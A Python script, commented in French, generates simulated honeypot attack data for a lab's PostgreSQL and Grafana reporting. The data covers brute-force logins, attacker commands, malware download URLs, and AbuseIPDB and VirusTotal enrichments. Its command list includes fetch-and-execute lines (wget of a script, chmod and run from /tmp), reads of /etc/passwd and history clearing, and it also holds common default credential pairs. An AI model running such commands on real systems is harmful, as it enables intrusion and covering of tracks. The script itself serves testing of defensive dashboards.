"""Générateur de FAUSSES attaques pour le labo MIEL (Grafana / reporting).

Remplit events, observables, enrichments et iocs dans le PostgreSQL du labo.

Exemples :
    python generate_fake_data.py --reset                 # 7 jours d'historique, 20 000 événements
    python generate_fake_data.py --reset --events 100000 # test de volumétrie
    python generate_fake_data.py --events 0 --live       # seulement du temps réel (Ctrl+C pour arrêter)
    python generate_fake_data.py --reset --events 0      # base vide (test « No data »)
"""
import argparse
import hashlib
import ipaddress
import random
import time
import uuid
from datetime import datetime, timedelta, timezone

import psycopg

DSN = "host=127.0.0.1 port=5432 dbname=miel user=miel password=miel_lab_pwd"

COUNTRIES = [  # (code ISO, poids, FAI possibles)
    ("CN", 30, ["China Telecom", "China Unicom", "Alibaba Cloud"]),
    ("US", 15, ["DigitalOcean", "Amazon AWS", "Comcast"]),
    ("RU", 10, ["Rostelecom", "Selectel"]),
    ("IN", 8, ["Bharti Airtel", "Reliance Jio"]),
    ("BR", 7, ["Vivo", "Claro"]),
    ("VN", 6, ["VNPT", "Viettel"]),
    ("KR", 5, ["Korea Telecom", "SK Broadband"]),
    ("DE", 5, ["Hetzner", "Deutsche Telekom"]),
    ("NL", 5, ["Leaseweb", "Serverius"]),
    ("FR", 4, ["OVH", "Orange"]),
    ("ID", 3, ["Telkom Indonesia"]),
    ("UA", 2, ["Kyivstar"]),
]
USERNAMES = ["root", "admin", "user", "ubuntu", "pi", "test", "oracle", "postgres",
             "ftpuser", "support", "guest", "deploy", "git", "nginx"]
PASSWORDS = ["123456", "password", "admin", "root", "toor", "raspberry", "12345",
             "qwerty", "admin123", "ubnt", "changeme", "1234", "default", "letmein"]
WEAK_CREDS = {("root", "root"), ("admin", "admin"), ("pi", "raspberry"), ("root", "123456"),
              ("ubuntu", "ubuntu"), ("user", "password")}
COMMANDS = ["uname -a", "cat /proc/cpuinfo", "whoami", "ls -la /tmp", "id", "cat /etc/passwd",
            "wget http://example.invalid/x.sh", "ps aux", "free -m", "crontab -l",
            "chmod +x /tmp/.x && /tmp/.x", "history -c", "curl -s ifconfig.me"]
MALWARE_NAMES = ["mirai.arm7", "mirai.x86", "gafgyt.mips", "xmrig.sh", "tsunami.bin", "kaiten.sh",
                 "dota3.tar.gz", "botx.arm", "mozi.m", "hajime.a", "perl-shellbot.pl", "sora.mpsl"]
TAGS = ["ssh-bruteforce", "scanner", "botnet", "malware-host", "tor-exit", "web-attack"]

EVENT_COLS = ("event_ts, inserted_at, session_id, src_ip, event_type, username, "
              "password, success, command, url, sha256")


def make_attackers(rng, n=300):
    """Pool d'IP publiques ; poids de Pareto : quelques IP très actives, beaucoup de discrètes."""
    ips = []
    while len(ips) < n:
        ip = ipaddress.IPv4Address(rng.getrandbits(32))
        if ip.is_global:
            ips.append(str(ip))
    return ips, [rng.paretovariate(1.2) for _ in ips]


def ip_profile(ip):
    """Profil AbuseIPDB déterministe : une même IP a toujours le même pays/FAI/score."""
    r = random.Random(ip)
    country, _, isps = r.choices(COUNTRIES, weights=[c[1] for c in COUNTRIES])[0]
    score = r.choices([r.randint(0, 25), r.randint(26, 74), r.randint(75, 100)], weights=[55, 25, 20])[0]
    status = r.choices(["enriched", "unknown", "pending", "quota", "error"],
                       weights=[80, 8, 6, 3, 3])[0]
    return {"country": country, "isp": r.choice(isps), "score": score, "status": status,
            "tags": r.sample(TAGS, r.randint(1, 2))}


def malware_samples(rng):
    hosts, _ = make_attackers(rng, len(MALWARE_NAMES))
    return [(f"http://{h}/{n}", hashlib.sha256(n.encode()).hexdigest())
            for h, n in zip(hosts, MALWARE_NAMES)]


def gen_session(rng, ts, ips, weights, samples, live=False):
    """Une session d'attaquant : connexion, essais de login, parfois commandes et téléchargement."""
    sid, ip = uuid.uuid4().hex[:12], rng.choices(ips, weights=weights)[0]
    rows, t = [], ts

    def add(kind, user=None, pw=None, ok=None, cmd=None, url=None, sha=None):
        nonlocal t
        lag = timedelta(seconds=rng.uniform(0.5, 3))
        ev_ts, ins = (t - lag, t) if live else (t, t + lag)
        rows.append((ev_ts, ins, sid, ip, kind, user, pw, ok, cmd, url, sha))
        t += timedelta(seconds=rng.uniform(0.5, 6))

    add("connect")
    logged = False
    for _ in range(rng.randint(1, 6)):
        user, pw = rng.choice(USERNAMES), rng.choice(PASSWORDS)
        logged = (user, pw) in WEAK_CREDS or rng.random() < 0.04
        add("login", user, pw, logged)
        if logged:
            break
    if logged:
        for cmd in rng.sample(COMMANDS, rng.randint(1, 5)):
            add("command", cmd=cmd)
        if rng.random() < 0.3:
            url, sha = rng.choice(samples)
            add("download", url=url, sha=sha)
    return rows


def sync_derived(conn, last_id):
    """Déduit observables, enrichissements et IoCs des événements apparus après last_id."""
    with conn.cursor() as cur:
        for typ, col in (("ip", "host(src_ip)"), ("url", "url"), ("sha256", "sha256")):
            cur.execute(f"""
                INSERT INTO observables (type, value, count, first_seen, last_seen)
                SELECT %s, {col}, count(*), min(event_ts), max(event_ts)
                FROM events WHERE id > %s AND {col} IS NOT NULL GROUP BY {col}
                ON CONFLICT (type, value) DO UPDATE SET
                    count = observables.count + EXCLUDED.count,
                    first_seen = LEAST(observables.first_seen, EXCLUDED.first_seen),
                    last_seen = GREATEST(observables.last_seen, EXCLUDED.last_seen)""",
                        (typ, last_id))

        cur.execute("""SELECT o.id, o.value, o.first_seen FROM observables o
                       WHERE o.type = 'ip' AND NOT EXISTS (SELECT 1 FROM enrichments e
                       WHERE e.observable_id = o.id AND e.source = 'abuseipdb')""")
        for oid, ip, first_seen in cur.fetchall():
            p = ip_profile(ip)
            done = p["status"] in ("enriched", "unknown")
            when = first_seen + timedelta(minutes=random.uniform(1, 5)) if done else None
            ok = p["status"] == "enriched"
            cur.execute("""INSERT INTO enrichments (observable_id, source, score, country_code, isp,
                           tags, status, enriched_at) VALUES (%s,'abuseipdb',%s,%s,%s,%s,%s,%s)""",
                        (oid, p["score"] if ok else None, p["country"] if ok else None,
                         p["isp"] if ok else None, p["tags"] if ok else None, p["status"], when))
            if ok and p["score"] >= 40:
                cur.execute("""INSERT INTO iocs (observable_id, verdict, score, rule, rules_version,
                               qualified_at) VALUES (%s,%s,%s,%s,'v1.0',%s)""",
                            (oid, "malveillant" if p["score"] >= 75 else "suspect", p["score"],
                             "abuseipdb>=75" if p["score"] >= 75 else "abuseipdb>=40", when))

        cur.execute("""SELECT o.id, o.value, o.first_seen FROM observables o
                       WHERE o.type = 'sha256' AND NOT EXISTS (SELECT 1 FROM enrichments e
                       WHERE e.observable_id = o.id AND e.source = 'virustotal')""")
        for oid, sha, first_seen in cur.fetchall():
            det = random.Random(sha).randint(0, 60)
            when = first_seen + timedelta(minutes=random.uniform(1, 5))
            cur.execute("""INSERT INTO enrichments (observable_id, source, vt_detections, status,
                           enriched_at) VALUES (%s,'virustotal',%s,'enriched',%s)""", (oid, det, when))
            if det >= 3:
                cur.execute("""INSERT INTO iocs (observable_id, verdict, score, rule, rules_version,
                               qualified_at) VALUES (%s,%s,%s,'vt>=3','v1.0',%s)""",
                            (oid, "malveillant" if det >= 10 else "suspect", det, when))
    conn.commit()


def max_id(conn):
    with conn.cursor() as cur:
        cur.execute("SELECT coalesce(max(id), 0) FROM events")
        return cur.fetchone()[0]


def insert_history(conn, rng, ips, weights, samples, total, days):
    now = datetime.now(timezone.utc)
    bursts = [now - timedelta(minutes=rng.uniform(0, days * 1440)) for _ in range(3)]
    rows = []
    while len(rows) < total:
        if rng.random() < 0.15:  # 15 % des sessions arrivent par rafales
            ts = rng.choice(bursts) + timedelta(minutes=rng.uniform(0, 20))
        else:
            ts = now - timedelta(seconds=rng.uniform(5, days * 86400))
        rows += gen_session(rng, min(ts, now), ips, weights, samples)
    with conn.cursor() as cur, cur.copy(f"COPY events ({EVENT_COLS}) FROM STDIN") as copy:
        for row in rows[:total]:
            copy.write_row(row)
    conn.commit()
    return total


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawTextHelpFormatter)
    ap.add_argument("--events", type=int, default=20000, help="événements d'historique (défaut 20000)")
    ap.add_argument("--days", type=float, default=7, help="durée de l'historique en jours (défaut 7)")
    ap.add_argument("--reset", action="store_true", help="vide les 4 tables avant de commencer")
    ap.add_argument("--live", action="store_true", help="puis ajoute une session toutes les --interval s")
    ap.add_argument("--interval", type=float, default=2.0)
    args = ap.parse_args()

    rng = random.Random(42)  # même pool d'IP à chaque lancement
    ips, weights = make_attackers(rng)
    samples = malware_samples(rng)
    rng = random.Random()

    with psycopg.connect(DSN) as conn:
        if args.reset:
            conn.execute("TRUNCATE iocs, enrichments, observables, events RESTART IDENTITY CASCADE")
            conn.commit()
            print("Tables vidées.")
        last_id = max_id(conn)
        if args.events > 0:
            n = insert_history(conn, rng, ips, weights, samples, args.events, args.days)
            sync_derived(conn, last_id)
            print(f"{n} événements d'historique insérés sur {args.days:g} jours.")
        if args.live:
            print("Mode temps réel : Ctrl+C pour arrêter.")
            try:
                while True:
                    last_id = max_id(conn)
                    rows = gen_session(rng, datetime.now(timezone.utc), ips, weights, samples, live=True)
                    with conn.cursor() as cur:
                        cur.executemany(f"INSERT INTO events ({EVENT_COLS}) "
                                        "VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)", rows)
                    conn.commit()
                    sync_derived(conn, last_id)
                    print(f"+{len(rows)} événements ({rows[0][3]})")
                    time.sleep(args.interval)
            except KeyboardInterrupt:
                print("Arrêt.")


if __name__ == "__main__":
    main()
